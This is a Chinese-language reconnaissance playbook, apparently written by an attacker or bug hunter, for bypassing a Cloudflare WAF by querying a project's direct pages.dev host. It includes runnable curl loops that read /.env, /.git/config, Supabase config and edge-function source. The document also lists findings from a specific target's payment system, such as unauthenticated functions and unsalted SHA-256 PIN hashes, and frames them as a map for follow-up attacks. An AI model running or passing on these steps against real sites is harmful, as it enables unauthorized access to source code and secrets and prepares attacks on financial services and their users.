# Cloudflare Pages 直连 host 部署源码目录 → 全项目树零凭据可读

## 适用面
- 目标跑在 Cloudflare Pages 上（响应头 `server: cloudflare` + `cf-ray`）。
- 自定义域（生产域名）边缘有 WAF：典型症状是 `/.env`、`/.git/*` 被 403/1020 拦。
- 目标是找**同项目但未被自定义域规则覆盖**的直连 host：`<project>.pages.dev` / `<brand>.pages.dev` / `<deploy-prefix>.pages.dev`。
- 纯只读 GET、零凭据、每发间隔 0.7~1.5s。

## 根因
Cloudflare Pages 项目部署的是**源码分支**而不是 `dist/` 构建产物，Pages 把源码目录当静态根托管：
- 首页 HTML 引用 `/src/main.tsx`（未构建的 TSX 原文），而不是 `/assets/index-<hash>.js`；
- `/.env`、`/package.json`、`/src/**.tsx`、`/vite.config.ts`、`/supabase/config.toml`、`/supabase/functions/**/index.ts` 全部按静态文件原样返回。
- 自定义域上的 WAF 规则只作用在自定义域的 host 上，直连 `<project>.pages.dev` 不过这套规则 ⇒ WAF 整体绕过。

## 前置条件
1. 已知生产自定义域，且确认它拦了 `.env`（只证明「WAF 拦」，不等于「文件不存在」）。
2. 能拿到可能的部署前缀：从 404 壳、遥测脚本、`x-deployment-id`、CI 徽章、前端注释里 grep；或直接猜 `<品牌>.pages.dev` / `<品牌>-ng.pages.dev` / `<品牌>store.pages.dev`。
3. 直连（`curl --noproxy '*'`），不要经过会改写响应的 mitm 代理。

## 复现步骤

### 0) DoH 双解析器判活（0 发包给目标）
```bash
CANDIDATES="<project>.pages.dev <project>-ng.pages.dev <brand>store.pages.dev <brand>-store.pages.dev"
for n in $CANDIDATES; do
  echo "### $n"
  curl -s -m 8 --noproxy '*' -H 'accept: application/dns-json' "https://cloudflare-dns.com/dns-query?name=$n&type=A"
  curl -s -m 8 --noproxy '*' "https://dns.google/resolve?name=$n&type=A"
done
```
判读：`Status=0` + 有 A 记录 = 存活；`Status=3`（NXDOMAIN，带 SOA）= 不存在。
本实例 8 个候选只有 `<brand>.pages.dev` 存活（172.66.44.199 / 172.66.47.57），其余 7 个双解析器全 NXDOMAIN。

### 1) 身份比对（确认是本目标，不是同名第三方）
```bash
curl -sk --noproxy '*' https://<host>/ | grep -Ei '<title>|meta name="(description|author)"|og:|main\.tsx|assets/index-'
```
- title / description / og / author 与生产自定义域**逐字一致**；
- 引用 `/src/main.tsx` = **源码形态部署**（高价值）；引用 `/assets/index-<hash>.js` = 已构建（价值低，别抱期待）。
- 旁证：`/README.md` 常含公司名、注册号、官网、联系电话。

### 2) 建 catch-all 分母（最关键，否则必然误报）
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  "https://<host>/zz-nonexist-$(date +%s)"
# 本实例：200 / 10899B / text/html / md5 efcfd823e0aa1ce3658c5b11rce577cd8
```
规则：**size 与 md5 都等于基线 = 该路径不存在（SPA 路由兜底）**；size 或 md5 偏离 = 真实文件。
不做这一步，会把所有 200 都当成泄露。

### 3) 静态根读取电池
```bash
for p in /.env /.env.production /.env.local /package.json /package-lock.json /bun.lockb /README.md \
         /vite.config.ts /tsconfig.json /tailwind.config.ts /components.json /postcss.config.js \
         /.git/HEAD /.git/config /.git/packed-refs /@vite/client \
         /supabase/config.toml /src/main.tsx /src/App.tsx /src/pages/Index.tsx \
         /src/integrations/supabase/client.ts /src/data/ratePages.ts; do
  printf "%-45s" "$p"
  curl -sk -m 20 --noproxy '*' -A "$ARTEX_UA" -o "r_$(echo $p|tr '/[]@*' '_____')" \
       -w ' code=%{http_code} size=%{size_download}\n' "https://<host>$p"
  sleep 0.8
done
```
命中判据：size 偏离 catch-all，且 content-type 非 `text/html`，或 body 含 `import` / `export` / `KEY=` / `[core]` / `DIRC`。

### 4) 顺藤摸到函数源码（本项目最高价值部分）
1. 先取 `/supabase/config.toml`：拿到全部 Edge Function 清单与 `verify_jwt` 开关；
2. 按清单逐个取 `/supabase/functions/<name>/index.ts`；
3. 再取 `/supabase/functions/_shared/*.ts`：看 `adminClient()` / `authedUser()` / `getSecretForMode()` 的实现与密钥来源。
   本实例 `_shared/paystack.ts` 中 `const SERVICE_KEY = Deno.env.get("SUPABASE_SERVICE_ROLE_KEY")!;` ⇒ 源码零硬编码凭据，
   这是把定级压在 high 而不是 critical 的依据；同时 4 个资金函数首行即 `authedUser`，属 fail-closed（不能直接匿名调用）。

### 5) 负向确认「不是 Vite dev server」
```bash
curl -sk --noproxy '*' -o /dev/null -w '%{size_download}\n' https://<host>/@vite/client
```
若返回 catch-all 同 size ⇒ 没有 dev server 在跑，`/@fs/` 任意文件读取面**不成立**，不要再投入时间。

## 本实例命中清单（供模式对照）
| 路径 | code / size | 价值 |
|---|---|---|
| `/.env` | 200 / 350B | VITE_SUPABASE_PROJECT_ID / URL / PUBLISHABLE_KEY（anon 角色，设计公开） |
| `/package.json` `/package-lock.json` `/bun.lockb` | 200 / 2787B / 230748B / 196413B | 依赖与版本指纹 |
| `/README.md` | 200 / 1140B | 公司注册号、官网、电话 |
| `/supabase/config.toml` | 200 / 710B | **13 条 `verify_jwt = false` 的 Edge Function 清单** |
| `/supabase/functions/paystack-init-withdrawal/index.ts` | 200 / 5485B | 提现全链路：PIN 校验（无盐 sha256，6 位数字）→ 扣款 → `/transfer` |
| `paystack-create-recipient/index.ts` | 200 / 2218B | 新增打款收款人 |
| `paystack-init-deposit/index.ts` | 200 / 2624B | 存款发起 |
| `paystack-webhook/index.ts` | 200 / 6537B | HMAC-SHA512 双 secret 试探判 mode、`charge.success` 入账、退款状态机 |
| `_shared/paystack.ts` | 200 / 2597B | `adminClient` / `authedUser` / 密钥读取方式 |
| `/src/App.tsx` | 200 / 5146B | 完整路由表 |

## 影响判读（别夸大，也别缩小）
- **成立**：资金链路实现、后端数据模型（profiles / wallets / wallet_transactions / withdrawal_requests / bank_accounts / user_pins / payment_intents / paystack_events / app_settings 等 11 张表）、`verify_jwt=false` 函数清单全部匿名可读。
- **未直接拿到密钥**：密钥均 `Deno.env.get(...)`，无硬编码；`.env` 里只有 anon/publishable key（设计公开）。
- **但给出了后续打点地图**：`verify_jwt=false` 的 13 条函数是匿名可调候选；schema 里 `user_pins.pin_hash = 无盐 sha256(6 位数字 PIN)`，一旦拿到库即可秒破。
- 未调用任何 Edge Function、未写入目标、未读取业务数据行。

## 失败时的常见原因
1. **只测自定义域，看到 403 就放弃** —— WAF 拦 ≠ 文件不存在，必须换直连 host 复测。
2. **不建 catch-all 基线** —— 把 SPA 路由兜底返回的 200/index.html 当成源码泄露（最常见误报）。
3. **候选名全靠猜** —— 先从部署产物、`x-deployment-id`、遥测脚本里拿前缀，再用 DoH 双解析器验活。
4. **走代理** —— 响应被改写或 TLS 断连，得出全阴性假结论。
5. **把 `/src/main.tsx` 200 直接判成 Vite dev server** —— 先测 `/@vite/client`，落 catch-all 则 `@fs/` 面不成立。
6. **只拿 `.env` 就收工** —— 真正的价值在 `/supabase/config.toml` + `functions/**/index.ts` + `_shared/*.ts`。

## 证伪条件
- 任意候选 `<project>.pages.dev` 的 `GET /` 引用的是 `/assets/index-*.js`（已构建）且所有读取路径 size/md5 等于 catch-all ⇒ 本路线不成立。
- 若 `/.env` 等路径返回 401/403 而非 200 ⇒ 该 host 也有访问控制，需另找入口。